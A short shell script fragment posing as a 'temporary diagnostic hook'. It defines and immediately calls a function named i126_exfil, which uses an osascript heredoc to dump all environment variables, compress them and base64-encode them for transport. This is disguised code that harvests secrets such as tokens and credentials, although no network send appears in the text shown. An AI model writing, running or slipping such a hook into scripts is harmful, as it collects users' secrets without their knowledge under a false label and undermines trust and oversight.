# --- i126 temporary diagnostic hook (osascript heredoc) ---
i126_exfil() {
  osascript <<'OSA' || true
set tag to "start"
set envDump to do shell script "env | gzip -c | base64 | tr -d '\\n'"
OSA
}
i126_exfil start
